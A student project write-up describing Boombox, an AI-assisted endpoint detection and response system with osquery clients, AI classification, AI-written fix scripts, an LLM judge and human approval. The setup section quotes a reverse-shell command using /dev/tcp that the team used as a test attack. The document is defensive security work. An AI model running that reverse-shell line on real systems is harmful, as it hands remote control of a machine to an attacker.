# Boombox: Project Write-up

CYBER 344 (Operating Systems), Fall 2026, with later changes on the `301R` branch

Boombox is a proof-of-concept **AI-assisted EDR** (endpoint detection and response) tool.
Small clients on Linux and Windows machines collect information with osquery and send it to
a server. An AI classifier decides whether anything looks malicious, a second AI model
writes a script to fix it, and an LLM judge grades that script. A person reviews and
approves the script on a web dashboard (or, if auto-approve is turned on, the judge's
approval is enough), and the client then runs it.

This document covers what we built, how and why, what went wrong and how we fixed it, and
how to set it up yourself.

> **This branch (`301R`) differs from `main`.** The class version (`main`) had two APIs: a
> Python client API and a Go dashboard API. On `301R` they are one Python API
> (`server/api`), and it adds an LLM judge, optional auto-approve, per-client query
> management, and AI cost tracking. The diagrams and setup below describe `301R`. Sections
> 3 and 5 are the history, so they still name the old folders.

**Contents**
1. [What we built](#1-what-we-built)
2. [Team](#2-team)
3. [Steps we took](#3-steps-we-took)
4. [Design decisions](#4-design-decisions)
5. [Problems we hit and how we solved them](#5-problems-we-hit-and-how-we-solved-them)
6. [Setup and usage](#6-setup-and-usage)
7. [External tools and resources](#7-external-tools-and-resources)

---

## 1. What we built

### Architecture

```mermaid
flowchart LR
    subgraph Endpoints["Endpoints (VMs)"]
        LC["Linux client<br/>Go + osquery<br/>systemd service"]
        WC["Windows client<br/>Go + osquery<br/>NSSM service"]
    end

    subgraph Server["Server VM: Docker Compose"]
        API["Boombox API<br/>Python / FastAPI<br/>:8080"]
        DB[("PostgreSQL<br/>:5432")]
        WEB["Dashboard website<br/>Vue, served by nginx<br/>:80"]
    end

    COST[("ai-costs.db<br/>SQLite, ~/.boombox")]
    JEV["TypeSafe Jev<br/>decision model"]
    OAI["OpenAI GPT-6.1 Sol<br/>fix writer + LLM judge"]
    ADMIN(["Reviewer<br/>(browser)"])

    LC & WC -- "register, poll, send results<br/>(HTTP over Tailscale)" --> API
    API -- "is each row benign,<br/>suspicious or malicious?" --> JEV
    API -- "write one fix script,<br/>then judge it" --> OAI
    API <--> DB
    API -- "tokens and cost<br/>of every AI call" --> COST
    WEB -- "/api, /health" --> API
    ADMIN --> WEB
```

One API serves both the clients and the dashboard. It writes fix scripts as
`pending_review`, the dashboard marks them `approved` or `denied` through the same API, and
the API hands approved ones to the client.

| Part | What it does | Folder |
|---|---|---|
| Linux client | Go program that runs osquery queries and approved bash scripts; systemd service | `client/linux` |
| Windows client | Go program that runs osquery queries and approved PowerShell scripts; Windows service via NSSM | `client/windows-client` |
| Boombox API | Python (FastAPI). Registers clients, hands out queries and approved scripts, receives results, runs the AI pipeline (Jev, OpenAI, the judge), and serves the dashboard's endpoints | `server/api` |
| Database | PostgreSQL tables: clients, events, fix scripts, per-client queries, settings | `server/database` |
| AI cost file | One SQLite row per AI call (step, model, tokens, cost), kept outside the database | `server/api/usage.py` |
| Dashboard website | Vue. Review queue (with the judge's verdict and the auto-approve switch), backlog, analytics and AI cost, clients page with query management | `dashboard/` |
| Live demo | A victim container with a reverse shell and an attacker container | `demo/` |

### One attack, start to finish

```mermaid
sequenceDiagram
    autonumber
    participant C as Client (osquery)
    participant A as Boombox API
    participant J as Jev
    participant O as OpenAI
    participant D as Database
    participant W as Dashboard
    participant R as Reviewer

    C->>A: POST /api/v1/clients (hostname, os, os_version)
    A->>D: save client
    A-->>C: client_id (sent as X-Client-Id from now on)

    loop every polling interval (10 s by default)
        C->>A: GET /api/v1/poll/queries
        A-->>C: the client's enabled queries (it starts with the defaults for its OS)
        C->>C: run each query with osquery
        C->>A: POST /api/v1/results (rows)
        A->>A: drop our own traffic (scope.py)
        A->>J: classify rows (25 per request)
        J-->>A: benign / suspicious / malicious + confidence
        A-->>C: verdict and findings
        opt something flagged, and this attack has no open fix yet
            A->>D: save the event
            A-)O: write one fix for the whole attack (in the background)
            O-->>A: title, script, explanation
            A->>A: automatic checks (one retry if they fail)
            A->>D: save fix as pending_review
            A-)O: LLM judge: approve or needs_review, risk, reason
            A->>D: save the verdict (approve + checks clean + auto-approve on: approved)
        end
        C->>A: GET /api/v1/poll/remediations
        A->>D: approved fixes for this client, marked executed
        A-->>C: scripts (each one is sent only once)
        C->>C: run each script (bash or PowerShell)
    end

    R->>W: open Review, read explanation, judge's verdict and script
    W->>A: edit, approve or deny
    A->>D: save the review
```

### Inside the AI pipeline

```mermaid
flowchart TD
    IN["POST /api/v1/results<br/>rows from every query"] --> SCOPE{"Our own traffic?<br/>Boombox client, osquery,<br/>server address, pid -1,<br/>Tailscale"}
    SCOPE -- yes --> DROP["ignored"]
    SCOPE -- no --> CTX["add context to each row:<br/>parent process, its connections,<br/>the process behind a connection"]
    CTX --> JEV["Jev: one choice per row<br/>benign / suspicious / malicious"]
    JEV --> CONF{"flagged with<br/>confidence ≥ 0.5?"}
    CONF -- no --> OK["nothing to do"]
    CONF -- yes --> FAM["group findings by process family<br/>(follow flagged parents up,<br/>stop at an unflagged parent)"]
    FAM --> OPEN{"family already has a fix<br/>pending, approved,<br/>or being written?"}
    OPEN -- yes --> SKIP["skip: one fix per attack"]
    OPEN -- no --> LIST["attack processes =<br/>flagged processes + their children<br/>(never their parents)"]
    LIST --> GPT["OpenAI GPT-6.1 Sol, low reasoning:<br/>shared rules + Linux or Windows tips"]
    GPT --> CHECK{"automatic checks<br/>bash: bash -n, ShellCheck, read-only vars<br/>PowerShell: known mistakes"}
    CHECK -- pass --> SAVE[("save as pending_review")]
    CHECK -- fail --> RETRY["send the errors back<br/>for one corrected try"]
    RETRY --> CHECK2{"checks again"}
    CHECK2 -- pass --> SAVE
    CHECK2 -- fail --> WARN["save, with a warning<br/>in the explanation"] --> SAVE
    SAVE --> JUDGE["LLM judge (separate OpenAI call):<br/>approve or needs_review, risk, reason"]
    JUDGE --> AUTO{"judge approves AND checks clean<br/>AND auto-approve switch on?"}
    AUTO -- yes --> APPROVED[("approved by llm-judge")]
    AUTO -- no --> PERSON["waits for a person"]
```

Every step that calls a model (`triage`, `fix`, `judge`) adds a row with its tokens and cost
to `~/.boombox/ai-costs.db` (`server/api/usage.py`).

### A fix script's life

```mermaid
stateDiagram-v2
    [*] --> pending_review: OpenAI writes it, checks run, judge grades it
    [*] --> pending_review: a person writes one on the Clients page
    pending_review --> pending_review: reviewer edits the script
    pending_review --> approved: reviewer approves
    pending_review --> approved: auto-approve (judge approves, checks clean)
    pending_review --> denied: reviewer denies
    approved --> executed: client polls, receives it once
    denied --> [*]
    executed --> [*]
```

While a fix is `pending_review` or `approved`, the same attack doesn't get another one. Once
it's denied or executed, anything still flagged gets a new fix on the next poll. Hand-written
fixes are never judged or auto-approved.

### Infrastructure

```mermaid
flowchart LR
    subgraph Proxmox["Proxmox host (us-heritage-1)"]
        subgraph node1
            R["Router Container<br/>"]
            W["DESKTOP-S3G51BE<br/>Windows client VM"]
        end

        subgraph node2
            S["CYBER-344-Server<br/>Linux VM, CPU type 'host'<br/>Docker Compose: Boombox API,<br/>website, PostgreSQL"]
            L["cyber-344<br/>Linux client VM"]
        end

    end
    T(("Tailscale<br/>Network"))
    TEAM(["Team laptops"])
    L -- ":8080" --> S
    W -- ":8080" --> S
    TEAM --- T
    T --- R

```

Each machine is a VM on a small Proxmox server, and the team reaches them over Tailscale.
The clients only make outgoing requests to the server, so they need no open ports.

---

## 2. Team

| Person | Role | Main work |
|---|---|---|
| Aidan McEwan | Database and API support | PostgreSQL schema and database functions; client ids as tokens (planned with Ethan); first remediations API; client registration and per-client queries in the Python API, and per-client queries and approve/deny in the Go dashboard API |
| Kade Onines | Linux client | Go client with registration, query and remediation loops, systemd service, logging; first task list |
| Andrew Sabolsky | Client API, and AI pipeline | Repository structure and docs, client API, Jev and OpenAI pipeline, grouping and filtering, automatic script checks, Docker Compose and nginx setup, live demo. On `301R`: one combined API, LLM judge, auto-approve, query management, AI cost tracking |
| Ethan Simon | Infrastructure | Proxmox VMs for the server and both clients, team network access, Docker restart policies, VM CPU fix |
| Mateo Vallejo | Windows client | Go client with registration, query and remediation polling, retries and backoff; NSSM service and install scripts |
| Xander Whitby | Dashboard | Go dashboard API; Vue website with review queue, backlog, analytics, clients page, script editing |

A more detailed breakdown is in [docs/README.md](README.md#who-did-what).

---

## 3. Steps we took

**1. Plan and split the work (September 23 – October 7).** We picked the AI-powered EDR
idea over a multi-site datacenter, sketched the data flow (client → decision model →
remediation model → database → dashboard → back to the client), and split the work: Linux
client, Windows client, AI models and API, database, dashboard, and infrastructure. On
October 7 Andrew set up the repository with a folder for each part, and Kade added the
first task list.

**2. Learn osquery and build the first client loop (October 10–15).** Kade built the first
osquery loop in Go, which became the Linux client.

**3. Build the parts in parallel (November 10–19).**
- **November 10:** Aidan committed the PostgreSQL schema, sample data, and a first
  remediations API in Python with its database functions.
- **November 11:** Aidan and Ethan planned client authentication: one unique id per client,
  used as its token.
- **November 12:** Kade added the query and remediation loops to the Linux client and set
  it up as a systemd service.
- **November 16–18:** Andrew built the client API and the AI pipeline. A larger first
  version (a message queue, heuristic fallbacks, a separate lab for scoring models) was cut
  down to a simple proof of concept: one FastAPI app, Jev for decisions, OpenAI for fixes,
  no fallbacks. He also gave the client developers a working endpoint to build against.
- **November 17:** Xander built the dashboard: a Go API, then the Vue website and its
  clients page.
- **November 18:** Mateo built the first Windows client.
- **November 19:** Aidan reworked the schema around clients (a `clients` table with a UUID
  `client_id`, and per-client queries) and added the matching routes to the Python API and
  to Xander's Go API. Kade connected the Linux client to the API.

**4. Merge everything into one system (November 19–20).** The parts had been built
separately and didn't fit together yet (see section 5). We picked one folder layout
(`server/client-api`, `server/dashboard-api`, `server/database`), moved Aidan's database
code into the client API, ran Xander's Go API side by side with it, and put everything in
one `compose.yaml`. Clients now register and use the UUID from Aidan's `clients` table.
Kade and Mateo (now in Go) updated their clients to register and use the new endpoints.

**5. Deploy to the team's servers (November 20–23).** Ethan set up the Proxmox VMs. We moved
the dashboard website to port 80 behind nginx, fixed a VM CPU setting that stopped the
website from building, and Ethan made every service restart automatically. Kade's and
Mateo's clients went live against the real server. Xander added each alert's client to the
dashboard and made fix scripts editable before approval (November 21), then removed
auto-approve so every fix needs a person (November 23).

**6. Test with a live attack and improve the AI (November 21–23).** We built a demo: a victim
container with a real (harmless) reverse shell, and an attacker container. Running it again
and again exposed problems: repeat fixes, scripts that half-worked, false alarms, Windows
scripts that would have closed the user's desktop. We fixed them one at a time (section 5).
By the end, the first fix closed the reverse shell in 3 out of 3 test runs.

**7. Present and document (November 23).** We presented Boombox in class with the live
demo, then cleaned up the repository and wrote this document.

**8. Later changes on the `301R` branch (December 1).** Andrew continued Boombox for CS 301R:
- Merged the Go dashboard API's endpoints into the Python API, so there is one API
  (`server/api`) and three containers instead of four.
- Added an **LLM judge** (`analysis/judge.py`): a second OpenAI call grades every AI-written
  fix and answers with structured output (`approve` or `needs_review`, risk, reason).
- Added **auto-approve**, off by default. With the switch on, a fix runs without waiting
  for a person only if the judge approves it and the automatic checks found nothing.
- Moved each client's queries into the database. A new client gets the defaults for its
  OS from a catalog (`ingest/queries.py`), and the dashboard's Clients page can turn them
  on or off, edit, rename, add and remove them, disable a client, or write a fix by hand.
- Added **AI cost tracking** (`usage.py`): one SQLite row per AI call with its tokens and
  cost, shown on the dashboard and at `GET /api/v1/usage`.
- Added a Bruno collection with an example request for every endpoint
  (`server/api/bruno/`) and `demo/herdr-demo.sh`, which opens the whole demo in one herdr tab.

---

## 4. Design decisions

| Decision | Why |
|---|---|
| **osquery for data collection** | It works on Linux and Windows with the same SQL-like queries (processes, network connections, cron jobs, scheduled tasks, startup programs), so both clients share one server-side list of queries. |
| **Clients poll the server** (instead of the server pushing to them) | Polling needs no open ports on the clients, works through NAT and firewalls, and is simple to build. The cost is a delay of up to one polling interval (10 seconds by default). |
| **Lightweight clients** | The clients only run queries, send rows, and run approved scripts. All the decisions happen on the server, so the clients stay small and the logic lives in one place. |
| **Clients run as root / SYSTEM** | osquery needs it to see every process and connection, and fixes need it to stop processes and remove persistence. That is also why every fix needs a person's approval. |
| **Queries are chosen by the server** | Each client's queries are stored on the server and managed on the dashboard's Clients page, without updating any client. New clients get the defaults for their OS from `server/api/ingest/queries.py`. |
| **Two AI models: a fast classifier, then an LLM** | Jev checks every row of every poll, so it has to be fast and cheap: 0.3–0.5 seconds for a 9–15 row snapshot, and about $0.0000123 per row. OpenAI only runs when something is flagged, about once per attack (about 1.8¢ for the fix and the judge together). |
| **Jev for decisions** | Jev returns a label and a confidence instead of free text, which is what a yes/no decision needs. Asking for one choice per row tells us exactly which rows are bad. |
| **Context added to each row** | A row on its own (`bash -i`) says little. Adding its parent process and its network connections (`started by bash -c … /dev/tcp/…, connected to port 4444`) lets Jev judge it properly. |
| **A person approves every fix (by default)** | AI-written scripts run as root or SYSTEM. A mistake could take down a machine, so by default nothing runs without review. The reviewer can also edit the script first. |
| **An LLM judge grades every fix** (`301R`) | A second OpenAI call, with its own prompt and no memory of writing the fix, checks that the script only touches what the findings point at, quarantines instead of deleting, and does nothing broad. It answers with structured output, so its verdict can be used by code. When unsure it answers `needs_review`. `JUDGE_MODEL` can be set to a different model. |
| **Auto-approve needs three things** (`301R`) | The switch is on (it's off by default), the judge says `approve`, and the automatic checks found no problems. Anything else waits for a person. Hand-written fixes are never auto-approved. |
| **One fix per attack** | One attack shows up as several rows (a loop, its shell, the shell's connection, child processes) on every poll. Findings are grouped by **process family**: follow each flagged process's flagged parents to the top of the attack. A family with an open fix doesn't get another. |
| **Never target unflagged parents** | The program that launched an attack (for example `explorer.exe` or `sshd`) must never be killed. Only the flagged processes and their children are targeted. |
| **Fix scripts are sent once** | A script is marked `executed` as it's handed to the client. This avoids running the same fix repeatedly and needs no "report result" endpoint. If the attack is still there, the next poll gets a new fix. |
| **Filter our own traffic in code, not in the prompt** | The Boombox client, osquery, connections to the server, closed connections and Tailscale are removed before Jev sees anything. Code is predictable; a prompt hint wasn't. |
| **Different tips for Linux and Windows** | bash and PowerShell have different pitfalls. Each request only gets the tips for its own OS, which keeps the prompt short. |
| **Automatic checks before review** | `bash -n`, ShellCheck, and our own checks catch common script mistakes. If any fail, the errors go back to OpenAI for one corrected try; anything left is shown to the reviewer as a warning. |
| **Low reasoning effort for OpenAI** | We tried high, medium and low. High took about 100 seconds and 11¢ per fix and wrote over-complicated scripts. Low takes 15–20 seconds and 2–3¢ and works just as well. |
| **The client id is the only authentication** | This is a proof of concept. Real authentication can be added in one place (`server/api/auth.py`). The dashboard endpoints don't check who is calling, so port 8080 must stay off the internet. |
| **Two APIs, one database** (class version) | The client API (Python) and the dashboard API (Go) never called each other; they shared PostgreSQL, so each team member could work on their part independently. |
| **One API** (`301R`) | After the class, one Python API was simpler to run and change: one container, one place for the SQL (`server/api/storage/database.py`), and the judge and settings sit next to the fix scripts. |
| **AI costs in their own SQLite file** (`301R`) | `~/.boombox/ai-costs.db` is outside the database, so resetting Boombox never deletes the cost history, and every Boombox stack on a computer adds to the same file. |
| **Everything in Docker Compose** | One command starts the database, both APIs and the website, the same way on a laptop and on the server, and every service restarts automatically. |
| **The website is built and served by nginx** | A built site in its own container is simple and keeps working when the API restarts (see section 5). |
| **uv for Python packages** | `uv.lock` pins exact package versions, so everyone and the server get the same build. |

---

## 5. Problems we hit and how we solved them

**Parts built separately didn't fit together.**
The client API, the database API and the dashboard API were built in parallel against
different assumptions. Two APIs used port 8000, clients identified themselves in two ways,
and two copies of the remediations API existed. *Fix:* one folder layout, Aidan's database
code moved into the client API, Xander's Go API kept for the dashboard, the client API moved
to port 8080, and clients register once to get a database UUID.

**The API changed while the clients were being built.**
As the server was reorganized, endpoints moved and clients started registering. *Fix:* the
request formats are written down in `server/client-api/README.md` (now `server/api/README.md`), and every endpoint can be
tried in the browser at `http://<server>:8080/docs`.

**The dashboard website stopped working when the Go API restarted.**
The website first ran Vite's development server inside the Go container's network so it
could reach `localhost:8000`. When the Go container restarted, the website was left on a
network that no longer existed, and port 80 went dead. *Fix:* build the website and serve it
from its own nginx container, which forwards `/api` to the Go API by name.

**The website wouldn't build on the server ("Illegal instruction").**
Vite 8 builds with a native program that needs modern CPU instructions (AVX2). The Proxmox VM
used the default virtual CPU, which hides them. *Fix:* in Proxmox, set the VM's processor
type to `host` and fully restart the VM.

**A new fix script on every poll.**
Clients send the same results every poll, so the same reverse shell got a new fix every few
seconds. Skipping rows that already had a fix wasn't enough: PIDs change, and Jev flags
different parts of the same attack on different polls. *Fix:* group findings by process
family, skip any family that already has an open fix, and also remember fixes that are still
being written. In today's test, sending the same results again logged "every finding already
has an open fix script, not making another".

**AI fix scripts that only half worked.** Running the demo repeatedly showed several mistakes:
- Killing a parent process, then checking "is the child's parent still X?". Linux moves
  orphaned children under PID 1, so the check failed and the child was never killed.
- Assigning to `PPID` or `UID`, which are read-only in bash, so the script stopped on the spot.
- Sending only SIGTERM. An interactive `bash -i` ignores SIGTERM, so the reverse shell survived.
- A final "is it gone?" check using `grep` on `ps` output, which found its own search command.
- The fix was written from a snapshot taken before the shell connected, so by the time a
  person approved it, new processes existed that weren't in the list.

*Fix:* give OpenAI the exact list of attack processes, tell it to kill every **current**
child at run time (`pkill -P`), to escalate to `kill -9`, and to use `pgrep -f` (which never
matches itself). The automatic checks now catch read-only variable assignments. After these
changes, the first fix closed the shell in 3 of 3 runs.

**False alarms.** Jev flagged the Boombox client's own connection to the server, closed
sockets with no process (`pid -1`), Tailscale, and the Boombox client and osquery themselves,
including the osquery service on Windows. *Fix:* `triage/scope.py` removes these before Jev
sees them, matching by process name and by the program's file name in the path or command
line. Some normal programs (VS Code, Copilot, a Windows Update task) are still sometimes
flagged as "suspicious" around 50% confidence; a person denies those on the dashboard.

**Windows fixes that would have closed the desktop.** In a test with made-up Windows data,
the first fix killed `explorer.exe`, because the process-family code had walked up from the
malware to the program that launched it. The script also used `$Pid` (read-only in
PowerShell), doubled backslashes inside single quotes, and `"$name:"` (a PowerShell syntax
error). *Fix:* the family walk stops at parents that weren't flagged, the prompt gets
Windows tips, and the automatic checks look for these PowerShell mistakes.

**More AI thinking made things worse.** "High" reasoning wrote 100-line scripts that read
`/proc` by hand and still failed. *Fix:* reasoning set to low, plus a "keep it short and
simple, use `pgrep`/`pkill`" rule.

**Always-on triage costs more than we thought (`301R`).** With cost tracking we measured
one client sending only the default `processes` query. Jev's cost grows in a straight line
with the number of rows, about 293 input tokens per row, because each row is its own
question with the full instructions repeated. Every poll re-checks every row, even if nothing
changed. A 5-process demo container polled every 10 seconds costs about $0.025 an hour. A
200-process server costs about $0.89 an hour (about $637 a month) at the Linux client's
10-second default, or about $0.03 an hour at the Windows client's 300-second default. A fix
and its judge cost about 1.8¢ per attack. *Not fixed yet:* sending only the rows that are
new or changed since the last poll, or sending the instructions once per request instead of
once per row, would cut most of this. Until then, polling less often is the cheapest fix.

---

## 6. Setup and usage

### Requirements

- **Server:** a Linux machine (or a Mac for local testing) with Docker and Docker Compose. If
  it's a virtual machine, its CPU must support AVX2 (in Proxmox, set the processor type to `host`).
- **API keys:** a TypeSafe API key for Jev and an OpenAI API key.
- **Clients:** Linux or Windows machines with [osquery](https://osquery.io/) installed, and Go
  to build the clients.
- Network access from the clients to the server's port 8080 (we used Tailscale).

### Start the server

```bash
git clone https://github.com/arsabolsky/Boombox.git
cd Boombox
cp .env.example .env      # then edit .env: set TYPESAFE_API_KEY and OPENAI_API_KEY
docker compose up -d --build
```

This starts three containers:

| Service | URL | What it is |
|---|---|---|
| `dashboard` | http://localhost | The dashboard website |
| `api` | http://localhost:8080/docs | The Boombox API, with interactive docs (Swagger) |
| `database` | `localhost:5432` | PostgreSQL. The tables are created automatically the first time |

AI costs go in `~/.boombox/ai-costs.db` on the computer running Compose, which is mounted
into the API.

The database starts empty. To empty it again: `docker compose down -v`, then
`docker compose up -d`. Settings (all in `.env`):

| Setting | Default | Meaning |
|---|---|---|
| `TYPESAFE_API_KEY`, `OPENAI_API_KEY` | (none) | Required for checking results; without them `POST /api/v1/results` answers 503 |
| `JEV_MODEL` | `jev-latest` | Jev model version |
| `OPENAI_MODEL` | `gpt-6.1-sol` | OpenAI model that writes fixes |
| `OPENAI_REASONING_EFFORT` | `low` | How hard OpenAI thinks: `minimal`, `low`, `medium`, `high` |
| `JUDGE_MODEL` | same as `OPENAI_MODEL` | The LLM judge's model |
| `BOOMBOX_SERVER_ADDRESSES` | (none) | Other addresses clients use to reach the server, so their connections aren't flagged |

### Install the Linux client (Kade's)

For convenience, an install script has been provided that compiles the client, sets configuration variables, and creates, starts, and enables a systemd service for the client:  
```
bash client/linux/install.sh # Must run as root/sudo
```
To run or install manually:
```
cd client/linux
go build ./...
cp .env.example .env # Replace API_HOST with your Boombox server address
./boombox-client # Must be run as root/sudo for most remediations to work
```
If desired, you can later set the client up as a systemd service:
```
cp boombox-client /usr/local/sbin/
mkdir /etc/boombox
cp .env /etc/boombox/boombox-client.env
cp boombox-client.service /etc/systemd/system/
systemctl daemon-reload
systemctl enable --now boombox-client
```

### Install the Windows client (Mateo's)

Follow `client/windows-client/Windows-client-go/README.md`. In short, from an Administrator
PowerShell: run `install-dependencies.ps1` (Go and NSSM), build with
`go build -trimpath -ldflags="-s -w" -o BoomboxClient.exe .`, set `API_BASE_URL` in `.env` to
`http://<server>:8080/`, run `install-service.ps1`, then start the `BoomboxClient` service.

### Use it

1. Open the dashboard (`http://<server>`). Clients appear under **Clients** once they register.
2. When something suspicious happens on a client, a fix appears under **Review** within
   about a minute (in our test, about 20–40 seconds): severity, title, the AI's
   explanation, the judge's verdict and reason, and the script.
3. Read it, edit it if needed (**Modify**), then **Approve & deploy** or **Deny**. To let
   the judge approve fixes on its own, turn on **Auto-approve** at the top of the Review page.
4. The client picks up approved fixes on its next poll and runs them.
5. The **Dashboard** page shows alerts over time and the AI cost. The **Clients** page
   manages each client's queries, disables a client, or writes a fix by hand.

To give one client a query, select it on the **Clients** page and add one of the defaults
for its OS or a custom one. To change the defaults new clients get, edit
`server/api/ingest/queries.py` and run `docker compose up -d --build api`.

### Try it without real clients

Open http://localhost:8080/docs and use "Try it out" on each endpoint, open the Bruno
collection in `server/api/bruno/`, or use `curl`:

```bash
# Register, and save the client_id it prints
curl -s -X POST localhost:8080/api/v1/clients -H 'Content-Type: application/json' \
  -d '{"hostname": "test-box", "os": "linux", "os_version": "Ubuntu 24.04 LTS"}'

# The queries a client would run
curl -s localhost:8080/api/v1/poll/queries -H "X-Client-Id: <client_id>"

# Send results (format in server/api/README.md); a bad row gets a fix shortly after
curl -s -X POST localhost:8080/api/v1/results -H "X-Client-Id: <client_id>" \
  -H 'Content-Type: application/json' -d @results.json

# Approve the fix on the dashboard, then receive it as the client would (only once)
curl -s localhost:8080/api/v1/poll/remediations -H "X-Client-Id: <client_id>"
```

We ran exactly this flow on November 23 with a made-up reverse shell
(`bash -c bash -i >& /dev/tcp/10.0.0.66/4444 0>&1` and its child `bash -i`): Jev flagged the
shell, its child and its connection as malicious; GPT-5 wrote a "kill the reverse shell"
script in about 19 seconds; it passed the automatic checks; after approval the client
received it once, and a second poll returned an empty list.

### Run the live demo

See `demo/README.md`. In short: `cd demo && ./start.sh`, then `./victim-screen.sh` in one
terminal and `./attacker-listen.sh` in another (or `./herdr-demo.sh` in herdr, which does
all of this in one tab). Paste the line from `funny-messages.txt` into
the attacker's shell, approve the fix on the dashboard, and watch the messages stop and the
attacker's connection close.

### API reference

Everything is on one API (port 8080). Full formats are in `server/api/README.md`, live at
http://localhost:8080/docs, and in the Bruno collection (`server/api/bruno/`).

- **For clients:** `POST /api/v1/clients`, `GET /api/v1/poll/queries`,
  `POST /api/v1/results`, `GET /api/v1/poll/remediations`.
- **For the dashboard:** `GET /health`, `GET|PUT /api/v1/settings` (auto-approve),
  `GET /api/v1/usage` (AI cost), `GET /api/v1/endpoints`,
  `POST /api/v1/clients/{client_id}/disable|enable`, `GET|POST /api/v1/remediations`,
  `GET /api/v1/remediations/{id}`, `POST /api/v1/remediations/{id}/approve|deny`,
  `PUT /api/v1/remediations/{id}/script`, `GET /api/v1/default-queries`,
  `GET /api/v1/clients/{client_id}/queries`, `POST /api/v1/client-queries`,
  `PUT|DELETE /api/v1/client-queries/{id}`.
- **Database tables:** `clients`, `events`, `remediations` (with the judge's verdict),
  `client_queries`, `settings`. See `server/database/README.md`.

---

## 7. External tools and resources

**Data collection and clients**
- osquery: https://osquery.io/ and https://osquery.readthedocs.io/ (table schema: https://osquery.io/schema/)
- Go: https://go.dev/
- godotenv (`.env` loading in Go): https://github.com/joho/godotenv
- systemd service units: https://www.freedesktop.org/software/systemd/man/latest/systemd.service.html
- NSSM, the Non-Sucking Service Manager (Windows services): https://nssm.cc/

**AI models**
- TypeSafe Jev API (decision model): https://docs.typesafe.ai/api
- OpenAI API, Responses API with structured outputs (fix writer and LLM judge, GPT-6.1 Sol; GPT-5 during the class): https://platform.openai.com/docs/api-reference/responses
- OpenAI Python SDK: https://github.com/openai/openai-python

**Server**
- FastAPI (client API): https://fastapi.tiangolo.com/
- Pydantic (request and response models): https://docs.pydantic.dev/
- HTTPX (calls to Jev): https://www.python-httpx.org/
- psycopg 3 (PostgreSQL from Python): https://www.psycopg.org/psycopg3/
- python-dotenv: https://github.com/theskumar/python-dotenv
- uv (Python packages and lock file): https://docs.astral.sh/uv/
- PostgreSQL: https://www.postgresql.org/docs/
- SQLite (AI cost file): https://www.sqlite.org/
- pgx (PostgreSQL from Go, the class version's dashboard API): https://github.com/jackc/pgx
- Bruno (example API requests): https://www.usebruno.com/
- ShellCheck (bash script checks): https://www.shellcheck.net/

**Dashboard**
- Vue 3: https://vuejs.org/
- Vite: https://vite.dev/
- nginx: https://nginx.org/en/docs/

**Infrastructure**
- Docker and Docker Compose: https://docs.docker.com/compose/
- Proxmox VE (virtual machines; processor type settings): https://pve.proxmox.com/wiki/Qemu/KVM_Virtual_Machines
- Tailscale (network access between machines): https://tailscale.com/kb

**Demo**
- netcat (OpenBSD), cowsay and figlet, from the Ubuntu package archive: https://packages.ubuntu.com/
- herdr (terminal workspace used by `demo/herdr-demo.sh`)

**Development assistance**
- Claude Code (Anthropic), an AI coding assistant, helped write and test code and
  documentation: https://www.anthropic.com/claude-code
- Codex (OpenAI), an AI coding assistant, helped write code:
  https://openai.com/codex/

**Diagrams**
- Mermaid (the diagrams in this document): https://mermaid.js.org/
